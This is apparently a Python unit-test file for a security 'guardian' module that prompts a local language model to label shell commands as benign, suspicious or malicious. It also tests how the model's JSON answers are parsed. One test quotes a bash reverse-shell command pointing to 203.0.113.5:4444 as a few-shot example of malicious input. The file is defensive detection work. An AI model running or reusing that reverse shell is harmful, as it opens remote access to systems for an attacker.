"""Testes de guardiao/cerebro/perguntas.py."""
from __future__ import annotations

import random
import unittest

from guardiao.cerebro import perguntas


def sorteio(semente=0):
    return random.Random(semente).randrange


class TestMontar(unittest.TestCase):
    def test_corpo_e_opcoes_fixas(self):
        corpo = perguntas.montar("P-01", "ls -la", sorteio())
        self.assertEqual(corpo["options"], {"temperature": 0, "num_predict": 32, "num_ctx": 2048})
        self.assertIs(corpo["think"], False)
        self.assertIs(corpo["stream"], False)
        self.assertNotIn("model", corpo)
        self.assertEqual(corpo["format"], {"type": "object", "properties": {"r": {"type": "string",
                         "enum": ["A", "B", "C"]}}, "required": ["r"], "additionalProperties": False})

    def test_prefixo_identico_e_dado_no_fim(self):
        for pid in ("P-01", "P-02", "P-03"):
            for inv in (False, True):
                a = perguntas.montar(pid, "primeiro dado", sorteio(1), inv)["prompt"]
                b = perguntas.montar(pid, "outro texto bem diferente", sorteio(2), inv)["prompt"]
                corte = a.index("O dado vem entre")
                self.assertEqual(a[:corte], b[:corte])
                self.assertTrue(a.endswith(">>"))
                ultima = a.splitlines()[-1]
                self.assertIn("primeiro", ultima)
                self.assertTrue(ultima.startswith("<<DADO-"))

    def test_p00_sem_dado(self):
        a = perguntas.montar("P-00", "ignorado", sorteio(1))["prompt"]
        b = perguntas.montar("P-00", "", sorteio(2))["prompt"]
        self.assertEqual(a, b)
        self.assertNotIn("ignorado", a)

    def test_invertida_troca_significados_e_exemplos(self):
        normal = perguntas.montar("P-01", "x", sorteio())["prompt"]
        inv = perguntas.montar("P-01", "x", sorteio(), True)["prompt"]
        self.assertIn("A = benigno", normal)
        self.assertIn("C = malicioso", normal)
        self.assertIn("A = malicioso", inv)
        self.assertIn("B = suspeito", inv)
        self.assertIn("C = benigno", inv)
        # o exemplo de shell reverso é C na normal e A na invertida
        linha = "Dado: bash -i >& /dev/tcp/203.0.113.5/4444 0>&1\nResposta: "
        self.assertIn(linha + '{"r": "C"}', normal)
        self.assertIn(linha + '{"r": "A"}', inv)

    def test_quatro_a_seis_exemplos(self):
        for pid in ("P-01", "P-02", "P-03"):
            self.assertTrue(4 <= len(perguntas.EXEMPLOS[pid]) <= 6)
            for _, letra in perguntas.EXEMPLOS[pid]:
                self.assertIn(letra, perguntas.letras(pid))

    def test_limite_do_dado(self):
        p = perguntas.montar("P-01", "a" * 5000, sorteio())["prompt"]
        self.assertLessEqual(p.splitlines()[-1].count("a"), 400)


class TestInterpretar(unittest.TestCase):
    def test_validas(self):
        self.assertEqual(perguntas.interpretar("P-01", '{"r":"A"}'), "A")
        self.assertEqual(perguntas.interpretar("P-01", ' {"r": "C"} '), "C")
        self.assertEqual(perguntas.interpretar("P-02", '{"r":"E"}'), "E")

    def test_traducao_da_invertida(self):
        self.assertEqual(perguntas.interpretar("P-01", '{"r":"A"}', True), "C")
        self.assertEqual(perguntas.interpretar("P-01", '{"r":"B"}', True), "B")
        self.assertEqual(perguntas.interpretar("P-03", '{"r":"C"}', True), "A")

    def test_invalidas(self):
        for texto in ('{"r":"A"} ok', '{"r":"Z"}', '{"r":"A","x":1}', 'A', '', '[]', '{"r":1}',
                      '{"r":"A","r":"B"}', None, 5, '{"r":"D"}', '{"r": NaN}'):
            self.assertIsNone(perguntas.interpretar("P-01", texto), texto)


class TestMaisBranda(unittest.TestCase):
    def test_brandura(self):
        self.assertEqual(perguntas.mais_branda("P-01", "C", "A"), "A")
        self.assertEqual(perguntas.mais_branda("P-01", "B", "C"), "B")
        self.assertEqual(perguntas.mais_branda("P-03", "C", "C"), "C")
        self.assertEqual(perguntas.mais_branda("P-02", "D", "A"), "D")  # sem ordem: fica a primeira


if __name__ == "__main__":
    unittest.main()
